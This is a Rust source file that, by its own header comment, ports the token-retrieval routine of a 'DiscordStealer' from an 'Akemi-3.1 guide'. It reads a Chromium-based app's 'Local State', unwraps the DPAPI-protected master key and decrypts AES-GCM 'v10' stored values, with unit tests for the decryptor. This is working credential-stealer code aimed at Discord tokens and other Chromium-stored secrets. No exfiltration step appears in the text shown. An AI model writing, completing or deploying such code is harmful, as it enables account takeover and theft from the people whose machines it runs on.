// Chromium-style decryption (same scheme Discord's desktop apps use, since they're Electron/Chromium).
//
// 1. Read the app's "Local State" file -> os_crypt.encrypted_key (base64, prefixed with "DPAPI")
// 2. Strip the 5-byte "DPAPI" prefix, DPAPI-unprotect the rest -> AES-256 master key
// 3. Every value stored by the app is: b"v10" || nonce(12) || ciphertext+tag
//    Decrypt with AES-256-GCM using the master key.
//
// This is a 1:1 port of ChromiumDecryptor.java + DiscordStealer.retrieveChromeTokens
// from the Akemi-3.1 guide.

use aes_gcm::aead::Aead;
use aes_gcm::{Aes256Gcm, KeyInit};
use base64::Engine;

use crate::dpapi;
use crate::utils;

/// Read the DPAPI-wrapped master key from a Chromium-based app's "Local State".
pub fn load_master_key(local_state_path: &std::path::Path) -> Option<Vec<u8>> {
    let text = utils::read_file_lossy(local_state_path)?;
    let json: serde_json::Value = serde_json::from_str(&text).ok()?;

    let encrypted_key_b64 = json
        .get("os_crypt")?
        .get("encrypted_key")?
        .as_str()?;

    let raw = base64::engine::general_purpose::STANDARD
        .decode(encrypted_key_b64)
        .ok()?;

    // The key is wrapped as: b"DPAPI" (5 bytes) || DPAPI-protected key
    if raw.len() < 5 || &raw[0..5] != b"DPAPI" {
        return None;
    }

    match dpapi::dpapi_unprotect(&raw[5..]) {
        Ok(key) if key.len() == 32 => Some(key),
        Ok(_) => None,
        Err(e) => {
            eprintln!("  [warn] DPAPI unprotect failed: {}", e);
            None
        }
    }
}

/// Decrypt one Chromium-encrypted value (v10 || nonce(12) || ct+tag).
pub fn decrypt_value(master_key: &[u8], encrypted: &[u8]) -> Option<String> {
    if encrypted.len() < 15 || &encrypted[0..3] != b"v10" {
        return None;
    }

    let cipher = Aes256Gcm::new_from_slice(master_key).ok()?;
    let nonce = &encrypted[3..15];
    let ciphertext = &encrypted[15..];
    let plaintext = cipher
        .decrypt(aes_gcm::Nonce::from_slice(nonce), ciphertext)
        .ok()?;

    String::from_utf8(plaintext).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn decrypt_rejects_short_input() {
        let key = [0u8; 32];
        assert!(decrypt_value(&key, b"v10abc").is_none());
    }

    #[test]
    fn decrypt_roundtrip() {
        let key = [7u8; 32];
        let nonce = [9u8; 12];
        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();
        let ct = cipher
            .encrypt(aes_gcm::Nonce::from_slice(&nonce), b"secret_token".as_ref())
            .unwrap();
        let mut wrapped: Vec<u8> = b"v10".to_vec();
        wrapped.extend_from_slice(&nonce);
        wrapped.extend_from_slice(&ct);
        let out = decrypt_value(&key, &wrapped).unwrap();
        assert_eq!(out, "secret_token");
    }
}
